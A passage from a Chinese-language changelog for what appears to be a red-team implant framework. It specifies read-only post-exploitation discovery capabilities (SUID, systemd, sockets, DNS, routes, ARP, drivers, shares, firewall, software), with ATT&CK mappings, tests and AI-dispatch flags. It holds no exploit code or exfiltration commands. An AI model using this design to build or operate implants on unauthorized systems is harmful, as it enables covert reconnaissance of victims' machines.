  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/suid.rs`）：Linux 只读扫描标准可执行目录 `/usr/bin`、`/usr/sbin`、`/bin`、`/sbin`、`/usr/local/bin`、`/usr/local/sbin`（source 分别为 `usr_bin`/`usr_sbin`/`bin`/`sbin`/`usr_local_bin`/`usr_local_sbin`；对目录 canonicalize 去重，避免 `/bin`→`/usr/bin` 等合并符号链接重复；每目录最多 4096 项），仅使用 `lstat` 检查普通文件（跳过符号链接/目录），通过 mode 位 `04000`/`02000` 识别 setuid/setgid，解析 `/etc/passwd`、`/etc/group` 映射 owner/group（显示名缺失时回退数字字符串），mode 输出 4 位八进制（如 `4755`/`6755`）。`sources` 仅记录实际命中条目的目录。非 Linux 目标返回 `{supported:false, os, note}`。字段截断、去重、按 `(source,path,setuid,setgid,owner,group,uid,gid,mode,size_bytes)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.suid_enum` → `T1083`（File and Directory Discovery）；无新增世界模型投影（只读本地文件权限元数据枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestSuidEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::suid_enum_parsers_and_capability`（passwd/group 映射解析、排序截断去重、非法参数与能力调用；Linux 断言 supported/count，非 Linux 断言 supported=false）、Linux e2e `TestM10SuidEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与 `usr_bin` 来源校验）。
  - 边界：只读 `lstat` 元数据，不执行/读取/修改这些文件，不扫描任意目录（仅六个固定标准目录顶层、不递归子目录，不跟随符号链接）；不含文件能力（capabilities/xattr）、ACL 或 SUID 提权利用；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十三批：systemd 单元枚举（2027-01-01）**：
  - 新增内置能力 `linux.systemd_unit_enum`（总数 55；别名 `systemd_unit_enum`/`systemd-unit-enum`/`systemd_units`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.systemd_unit_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, units:[{name, source, type, path, description, exec_start, user, wanted_by}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/systemd.rs`）：Linux 只读扫描 `/etc/systemd/system`、`/run/systemd/system`、`/usr/lib/systemd/system`、`/lib/systemd/system`（source 分别为 `etc`/`run`/`usr_lib`/`lib`，按此优先级按单元名去重，每目录最多 4096 项，仅普通文件且 ≤256 KiB），仅收录 `service`/`timer`/`socket`/`mount`/`path`/`automount`，解析 `[Unit] Description`、`[Service] ExecStart`（多条以 ` ; ` 连接）/`User`、`[Install] WantedBy`/`RequiredBy`（去重空格连接），支持反斜杠续行与 `#`/`;` 注释；`sources` 仅记录实际收录过单元的目录。非 Linux 目标返回 `{supported:false, os, note}`。字段截断、去重、按 `(source,name,kind,path,description,exec_start,user,wanted_by)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.systemd_unit_enum` → `T1007`（System Service Discovery）；无新增世界模型投影（只读本地单元文件枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestSystemdUnitEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::systemd_unit_enum_parsers_and_capability`（单元文件解析/续行/多 ExecStart/排序截断去重/非法参数与能力调用；Linux 断言 sources/count，非 Linux 断言 supported=false）、Linux e2e `TestM10SystemdUnitEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与单元来源校验）。
  - 边界：只读，不修改/创建/启停/重载 systemd 单元，不调用 `systemctl`/D-Bus；仅扫描四个顶层目录的普通单元文件（不递归 `.wants`/`.d` drop-in，不含用户级 `~/.config/systemd/user`，不含 `generator` 运行时单元）；仅解析 `Description`/`ExecStart`/`User`/`WantedBy`/`RequiredBy` 字段；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十二批：Unix 域套接字枚举（2027-01-01）**：
  - 新增内置能力 `linux.unix_socket_enum`（总数 54；别名 `unix_socket_enum`/`unix-socket-enum`/`unix_sockets`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.unix_socket_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, sockets:[{path, type, state, flags, refcount, inode, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/unix_socket.rs`）：Linux 只读解析 `/proc/net/unix`（跳过表头、仅保留 Path 非空的命名套接字，包含 `@` 抽象套接字；Type 十六进制映射 `stream`/`dgram`/`raw`/`rdm`/`seqpacket`/`packet`/`other`，St 与 Flags 规范化为 `0x` 十六进制字符串，RefCount 十六进制转整数，Inode 十进制；source=`proc_net_unix`）。非 Linux 目标返回 `supported:false`。字段截断、去重、按 `(source,path,inode,type,state,flags,refcount)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.unix_socket_enum` → `T1049`（System Network Connections Discovery）；无新增世界模型投影（只读本地 IPC 套接字清单枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestUnixSocketEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::unix_socket_enum_parsers_and_capability`（`/proc/net/unix` 解析、抽象/匿名套接字处理、排序截断去重、非法参数与能力调用；Linux 断言 sources 含 `proc_net_unix`，非 Linux 断言 supported=false）、Linux e2e `TestM10UnixSocketEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`proc_net_unix` 来源校验）。
  - 边界：只读，不连接/绑定/删除套接字；仅 Linux `/proc/net/unix`，仅枚举 Path 非空的命名套接字（跳过匿名连接），St/Flags 保留原始十六进制值不作语义推断；不含 Netlink/VSOCK/其他协议族套接字；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十一批：DNS 与 hosts 配置枚举（2027-01-01）**：
  - 新增内置能力 `linux.dns_enum`（总数 53；别名 `dns_enum`/`dns-enum`/`dns`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.dns_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64，作用于各列表截断）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, nameservers:[...], search_domains:[...], options:[...], hosts:[{ip, hostnames:[...], source}]}`（`count` 为 hosts 条数）。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/dns.rs`）：Linux 解析 `/etc/resolv.conf`（`nameserver` 校验 IPv4/IPv6、`search`/`domain` 搜索域、`options` 去注释小写去重，source=`resolv_conf`）与 `/etc/hosts`（忽略 `#` 注释，IPv4/IPv6 校验，hostnames 小写去重，source=`hosts_file`）；Windows 读取 `%SystemRoot%\System32\drivers\etc\hosts`（source=`hosts_file`）并通过 advapi32 枚举 `HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces` 下各接口的 `NameServer`/`DhcpNameServer`（逗号/空白分隔 IP）与 `Domain`/`DhcpDomain`/`SearchList`（source=`tcpip_registry`）。字符串列表排序去重并按 `max_items` 截断，hosts 条目截断/去重/按 `(source,ip,hostnames)` 排序（`truncated` 标记任意列表截断）。
  - 报告 ATT&CK 映射 `linux.dns_enum` → `T1016`（System Network Configuration Discovery）；无新增世界模型投影（只读 DNS/hosts 配置枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestDNSEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::dns_enum_parsers_and_capability`（resolv.conf/hosts/nameserver 列表解析、终态化排序截断去重、非法参数与能力调用；Windows 实机断言 hosts_file 来源并读取注册表 DNS 配置）、Linux e2e `TestM10DNSEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`hosts_file`/`resolv_conf` 来源校验）。
  - 边界：只读，不修改 DNS/hosts 配置、不发 DNS 查询；Linux 仅 `/etc/resolv.conf` 与 `/etc/hosts`（不读取 systemd-resolved 运行时配置/resolvectl/DNS 缓存）；Windows 仅 hosts 文件与 Tcpip Interfaces 注册表字符串值（不调用 `GetNetworkParams`/DNS 客户端 API，不含 IPv6 邻居/DNS 缓存/搜索后缀策略细节）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十批：网络接口枚举（2027-01-01）**：
  - 新增内置能力 `linux.interface_enum`（总数 52；别名 `interface_enum`/`interface-enum`/`ifconfig`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.interface_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, interfaces:[{name, mac, mtu, state, loopback, addresses}]}`（`addresses` 为 `ip/prefix` 字符串数组）。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/interface.rs`）：Linux 通过 libc `getifaddrs` 遍历接口（`AF_INET`/`AF_INET6` 地址与前缀长度由 `ifa_netmask` 计算、`AF_PACKET` 读取 MAC 小写冒号格式、`IFF_UP`/`IFF_LOOPBACK` 推导 state/loopback），并按接口名从 `/sys/class/net/<if>/mtu` 读取 MTU（读取失败为 0）；source=`getifaddrs`。非 Linux 目标返回 `supported:false`。统一字段截断、地址排序去重、按 `(name,state,loopback,mac,mtu,addresses)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.interface_enum` → `T1016`（System Network Configuration Discovery）；无新增世界模型投影（只读接口清单枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestInterfaceEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::interface_enum_parsers_and_capability`（IPv4/IPv6 前缀长度计算、终态化排序截断/地址去重、非法参数与能力调用；Linux 断言接口≥1 且 sources 含 `getifaddrs`，非 Linux 断言 supported=false）、Linux e2e `TestM10InterfaceEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`getifaddrs` 与 `lo` 接口断言）。
  - 边界：只读，不修改接口/地址/路由；仅 Linux（通过 libc getifaddrs + `/sys/class/net` MTU），不枚举 Windows 适配器；不含接口统计计数（收发字节/包/错误）、网关/DNS、无线信息或虚拟网桥拓扑；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第九批：已加载模块/共享库枚举（2027-01-01）**：
  - 新增内置能力 `linux.module_enum`（总数 51；别名 `module_enum`/`module-enum`/`modules`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.module_enum.v1`、OS linux/windows、默认任务超时 20s）；参数 `pid`（0..4294967295，默认 0 表示植入体自身进程，其余为目标 PID）与 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, pid, sources, count, truncated, modules:[{name, source, path, base_address, size_bytes}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/modules.rs`）：Linux 读取 `/proc/<pid>/maps`（≤16 MiB，跳过 `[stack]`/匿名等非绝对路径映射，按路径聚合首次映射起始地址与地址跨度，name 取 basename，source=`proc_maps`）；Windows 使用 kernel32 `CreateToolhelp32Snapshot(TH32CS_SNAPMODULE|TH32CS_SNAPMODULE32)` + `Module32FirstW`/`Module32NextW` 枚举 `MODULEENTRY32W`（`szModule`/`szExePath`/`modBaseAddr`/`modBaseSize`，`CloseHandle` 由 drop guard 保证，source=`windows_modules`）。`pid=0` 解析为当前进程 ID；统一字段截断、去重、按 `(source,name,path,base_address,size_bytes)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.module_enum` → `T1082`（System Information Discovery）；无新增世界模型投影（只读模块清单枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestModuleEnumBuiltin`（别名/元数据/linter/pid 与 max_items 参数校验）、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::module_enum_parsers_and_capability`（`/proc/<pid>/maps` 聚合解析、排序截断去重、`pid`/`max_items` 非法参数、能力调用；Windows 实机断言模块 ≥1 且 sources 含 `windows_modules`，Linux 断言 `proc_maps`）、Linux e2e `TestM10ModuleEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`proc_maps` 来源校验）。
  - 边界：只读，不注入/加载/卸载模块；Linux 仅读取 `/proc/<pid>/maps`（非 root 读其他用户进程可能 `ACCESS_DENIED`/`NOT_FOUND`；不调用 `dl_iterate_phdr`、不读取 `/proc/<pid>/smaps`，大小字段为该路径映射的最小起始到最大结束跨度而非真实 ELF 体积）；Windows 仅 Toolhelp 模块快照（模块大小/基址，不含导出/版本/签名信息；`pid` 目标无权限或退出时返回错误）。只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第八批：路由表枚举（2027-01-01）**：
  - 新增内置能力 `linux.route_enum`（总数 50；别名 `route_enum`/`route-enum`/`route`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.route_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, routes:[{destination, gateway, mask, interface, metric, type, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/route.rs`）：Linux 只读解析 `/proc/net/route`（十六进制小端 IPv4 目标/网关/掩码转换点分十进制、metric，source=`proc_route`，type 归一化 `default`/`gateway`/`direct`）；Windows 调用 iphlpapi `GetIpForwardTable`（同步探测/不足缓冲重试/空表处理），解析 56 字节 `MIB_IPFORWARDROW`（dwForwardDest/Mask/NextHop 网络序 IPv4、dwForwardIfIndex、dwForwardMetric1），`interface`=`ifindex:<n>`，source=`windows_routes`，type 同样归一化 `default`/`gateway`/`direct`。字段截断、去重、按 `(source,destination,mask,gateway,interface,metric,type)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.route_enum` → `T1016`（System Network Configuration Discovery）；无新增世界模型投影（只读路由表枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestRouteEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::route_enum_parsers_and_capability`（`/proc/net/route` 解析、合成 Windows MIB_IPFORWARDROW 缓冲解析、排序截断去重、非法参数与能力调用；Windows 主机实跑断言 sources 含 `windows_routes`）、Linux e2e `TestM10RouteEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`proc_route` 来源校验）。
  - 边界：只读，不修改/刷新路由表；Linux 仅 IPv4 `/proc/net/route`（不含 IPv6 路由/策略路由表/多路由缓存）；Windows 仅 IPv4 `GetIpForwardTable`（不含 IPv6 路由、`interface` 仅 ifIndex 字符串、不含路由协议/年龄/多 metric 细节）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第七批：ARP/邻居缓存枚举（2027-01-01）**：
  - 新增内置能力 `linux.arp_enum`（总数 49；别名 `arp_enum`/`arp-enum`/`arp`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.arp_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{ip, mac, interface, state, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/arp.rs`）：Linux 只读解析 `/proc/net/arp`（跳过表头，flags `0x2`→`reachable` 否则 `incomplete`，MAC 小写，source=`proc_arp`）；Windows 调用 iphlpapi `GetIpNetTable`（同步探测/不足缓冲重试），解析 `MIB_IPNETROW`（24 字节：ifIndex/PhysAddrLen/8 字节物理地址/dwAddr 网络序 IPv4/dwType），type 映射 dynamic→`reachable`、static→`static`、invalid→`invalid`、other→`other`，`interface`=`ifindex:<n>`，source=`windows_arp`。字段截断、去重、按 `(source,ip,interface,mac,state)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.arp_enum` → `T1016`（System Network Configuration Discovery）；无新增世界模型投影（只读邻居表枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestArpEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::arp_enum_parsers_and_capability`（`/proc/net/arp` 解析、合成 Windows MIB_IPNETROW 缓冲解析、排序截断去重、非法参数与能力调用；Windows 主机实跑断言 sources 含 `windows_arp`）、Linux e2e `TestM10ArpEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`proc_arp` 来源校验）。
  - 边界：只读，不发送 ARP 请求、不修改/刷新邻居缓存；Linux 仅 `/proc/net/arp`（IPv4，不含 IPv6 邻居/`ip neigh`）；Windows 仅 IPv4 `GetIpNetTable`（不含 IPv6 邻居表、`interface` 仅 ifIndex 字符串、不作 DNS 反查）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第六批：磁盘/挂载枚举（2027-01-01）**：
  - 新增内置能力 `linux.disk_enum`（总数 48；别名 `disk_enum`/`disk-enum`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.disk_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, disks:[{name, source, mount_point, filesystem, type, options, read_only, remote}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/disk.rs`）：Linux 只读解析 `/proc/mounts`（source=`proc_mounts`、type=`mount`、解码 `\040` 等挂载转义、`ro` 选项标记只读、`nfs/cifs/sshfs/9p/...` 或含 `:` 源标记远端）与 `/proc/partitions`（source=`proc_partitions`、type=`partition`、仅含 name）；Windows 通过 `GetLogicalDriveStringsW`/`GetDriveTypeW`/`GetVolumeInformationW` 枚举逻辑盘（source=`windows_drives`、name=`C:`、mount_point=`C:\`、filesystem 为卷文件系统、type=`fixed|removable|network|cdrom|ramdisk|unknown`、`FILE_READ_ONLY_VOLUME` 标记 read_only、网络盘标记 remote）。字段截断、去重、按 `(source,name,mount_point,type,filesystem,options,read_only,remote)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.disk_enum` → `T1082`（System Information Discovery）；无新增世界模型投影（只读挂载/磁盘清单枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestDiskEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::disk_enum_parsers_and_capability`（`/proc/mounts`/`/proc/partitions` 解析、排序截断去重、非法参数与能力调用；Windows 主机实跑断言逻辑盘 ≥1 且 sources 含 `windows_drives`）、Linux e2e `TestM10DiskEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、`proc_mounts`/`proc_partitions` 来源校验）。
  - 边界：只读，不挂载/卸载/格式化卷；Linux 仅解析 `/proc/mounts` 与 `/proc/partitions`（不调用 `lsblk`/`df`/statvfs，不含容量/剩余空间/块设备容量）；Windows 仅逻辑盘符与卷文件系统（不含分区表/未分配磁盘/容量统计/网络共享内部路径）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第五批：驱动/内核模块枚举（2027-01-01）**：
  - 新增内置能力 `linux.driver_enum`（总数 47；别名 `driver_enum`/`driver-enum`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.driver_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, drivers:[{name, source, display_name, image_path, type, size_bytes, refcount, deps, state}]}`。
  - Go Workhorse 已于 Phase 3 删除，本能力仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/driver.rs`）：Linux 只读解析 `/proc/modules`（`name size refcount deps state`，`-` 依赖归一化为空，type=`module`，source=`proc_modules`，文件 ≤16 MiB）；Windows 枚举 `HKLM\SYSTEM\CurrentControlSet\Services` 下子键，读取 `Type` DWORD（仅 `kernel=0x1`/`filesystem=0x2`/`recognizer=0x8` 驱动服务，掩码 `0x0B`）及 `DisplayName`/`ImagePath` 字符串（source=`windows_drivers`，type 映射 `kernel|filesystem|recognizer`）。字段截断、去重、按 `(source,name,type,image_path,display_name,deps,state,size_bytes,refcount)` 排序并按 `max_items` 截断（`truncated` 标记）。
  - 报告 ATT&CK 新增 `T1518.001`（Security Software Discovery）并映射 `linux.driver_enum`；无新增世界模型投影（只读清单枚举）。
  - 测试：`internal/capability/builtin_test.go`（别名/元数据/linter/参数）、`internal/task/caps_v3_governance_test.go`（低噪声人工任务直接 `QUEUED`）、Rust `tests.rs::driver_enum_parsers_and_capability`（`/proc/modules` 解析、排序截断去重、非法参数与能力调用；Windows 主机实跑断言返回驱动 ≥1 且 sources 含 `windows_drivers`）、Linux e2e `TestM10DriverEnumCapability`（非法 `max_items` 与未知参数创建前拒绝；低噪声无需审批直接 COMMITTED；存在 `/proc/modules` 时校验 `proc_modules` 来源）。
  - 边界：只读，不加载/卸载模块或启动/停止驱动；Linux 仅解析 `/proc/modules`（不含 `/sys/module` 内置模块、`lsmod` CLI 或模块文件）；Windows 仅枚举 Services 注册表驱动类服务（不调用 SCM API、不含用户态服务与正在运行状态快照）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第四批：网络共享枚举（2027-01-01）**：
  - 新增内置能力 `linux.share_enum`（总数 46；别名 `share_enum`/`share-enum`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.share_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, shares:[{source, name, path, comment, type, protocol, access, clients, options, enabled}]}`。
  - Go Workhorse `implant/workhorse/caps_share*.go` 与 Rust Workhorse `implant/workhorse-rs/src/capability/share.rs` 双实现：Linux 只读解析 `/etc/samba/smb.conf`（忽略 `[global]`，取各共享节的 `path/comment/read only/writable/writeable/printable/printer/available`，source=`samba`、protocol=`smb`、type=`disk|print`）与 `/etc/exports`、`/etc/exports.d/*.exports`（最多 64 个文件；每个客户端规格一条记录，取 `clients`/`options`，包含 `rw` 选项则 access=`rw` 否则默认 `ro`，source=`nfs`、type=`export`，单文件 ≤16 MiB）；Windows 通过 netapi32 `NetShareEnum` level 1 枚举本机 SMB 共享（`SHARE_INFO_1` 名称/类型/备注，类型映射 `disk/print/device/ipc`，source=`windows_smb`，access=`unknown`，不读取共享密码或 ACL）。
  - 字段截断、去重、按 `(source,name,path,protocol,type,access,clients,options,comment,!enabled)` 排序并按 `max_items` 截断（`truncated` 标记）；报告 ATT&CK 新增 `T1135`（Network Share Discovery）并映射 `linux.share_enum`；无新增世界模型投影（只读配置枚举）。
  - 测试：`internal/capability/builtin_test.go`（别名/元数据/linter/参数）、`internal/task/caps_v3_governance_test.go`（低噪声人工任务直接 `QUEUED`）、`implant/workhorse/caps_share_test.go`（Samba/NFS 解析、排序截断去重与能力调用；Windows 实机断言本机共享 ≥1 且 sources 含 `windows_smb`）、Rust `tests.rs::share_enum_parsers_and_capability`（同断言）；Linux e2e `TestM10ShareEnumCapability`（非法 `max_items` 与未知参数创建前拒绝；低噪声无需审批直接 COMMITTED；存在主机 Samba/NFS 配置时校验来源回显，无配置时校验空结果）。
  - 边界：只读，不修改共享配置；Linux 仅解析上述配置文件，不调用 `smbd`/`exportfs`/`showmount`、不读取 `/proc/fs/nfs/exports` 或 Samba `include`/registry usershare；Windows 仅 `NetShareEnum` level 1（无路径/ACL/密码），需可访问本机 Server 服务；不枚举远程主机的 SMB 共享；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第三批：防火墙规则枚举（2027-01-01）**：
  - 新增内置能力 `linux.firewall_enum`（总数 45；别名 `firewall_enum`/`firewall-enum`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.firewall_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, rules:[{source, name, action, direction, protocol, port, remote, enabled, raw}]}`。
  - Go Workhorse `implant/workhorse/caps_firewall*.go` 与 Rust Workhorse `implant/workhorse-rs/src/capability/firewall.rs` 双实现：Linux 只读解析 `/etc/iptables/rules.v4|v6`、`/etc/sysconfig/iptables|ip6tables`（source=`iptables`）、`/etc/ufw/user.rules|user6.rules`（source=`ufw`）、`/etc/nftables.conf`（source=`nftables`），单文件 ≤16 MiB；Windows 枚举 `HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules` 规则字符串（source=`windows_firewall`，解析 `Name/Action/Active/Dir/Protocol/LPort/RemoteAddress` 等，`Active=FALSE` 标记禁用）；动作归一化为 `allow/deny/reject/unknown`，协议 6/17/1/58 映射 `tcp/udp/icmp/icmpv6`，端口/远端空值/`*`/`any` 归一化为 `any`，方向按链名/`Dir`/`iif`/`oif` 归一化为 `in/out/any`；字段截断、去重、按 `(source,name,action,direction,protocol,port,remote,!enabled,raw)` 排序并按 `max_items` 截断（`truncated` 标记）。
  - 报告 ATT&CK 新增 `T1016`（System Network Configuration Discovery）并映射 `linux.firewall_enum`；无新增世界模型投影（只读配置枚举）。
  - 测试：`internal/capability/builtin_test.go`（别名/元数据/linter/参数）、`internal/task/caps_v3_governance_test.go`（低噪声人工任务直接 `QUEUED`）、`internal/report/attack.go` 映射、`implant/workhorse/caps_firewall_test.go`（ufw/iptables/nftables/Windows 规则解析、排序截断去重与能力调用；Windows 主机断言真实注册表规则 ≥1 且 sources 含 `windows_firewall`）、Rust `tests.rs::firewall_enum_parsers_and_capability`（同断言）；Linux e2e `TestM10FirewallEnumCapability`（非法 `max_items` 与未知参数创建前拒绝；低噪声无需审批直接 COMMITTED；存在主机防火墙文件时校验来源回显，无文件时校验空结果）。
  - 边界：只读，不修改防火墙；仅解析上述配置文件/注册表规则字符串，不调用 `iptables`/`nft`/`ufw` CLI、不读取内核运行时规则或 Windows COM/WFP 动态策略；nftables 为基础行解析；Windows 需要可读 FirewallRules 注册表项；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第二批：已安装软件清单枚举（2027-01-01）**：
  - 新增内置能力 `linux.software_enum`（总数 44；别名 `software_enum`/`software-enum`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.software_enum.v1`、OS linux/windows、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, packages:[{name, version, publisher, arch, source}]}`。
  - Go Workhorse `implant/workhorse/caps_software*.go` 与 Rust Workhorse `implant/workhorse-rs/src/capability/software.rs` 双实现：Linux 解析 `/var/lib/dpkg/status`（仅 `Status: install ok installed`，字段 Package/Version/Architecture/Maintainer）与 `/var/lib/apk/db/installed`（P/V/A/m 块），单文件 ≤16 MiB，字段截断（name 256/version 128/publisher 256/arch 64）；Windows 枚举 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall`、`HKLM\SOFTWARE\WOW6432Node\...\Uninstall` 与 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall` 子键的 DisplayName/DisplayVersion/Publisher，跳过空 DisplayName、`SystemComponent=1` 与带 `ParentKeyName` 的更新子项，arch 分别标记 `amd64`/`x86`；统一去重、按小写名称→名称→版本→source→arch→publisher 排序并截断 `max_items`（`truncated` 标记）。
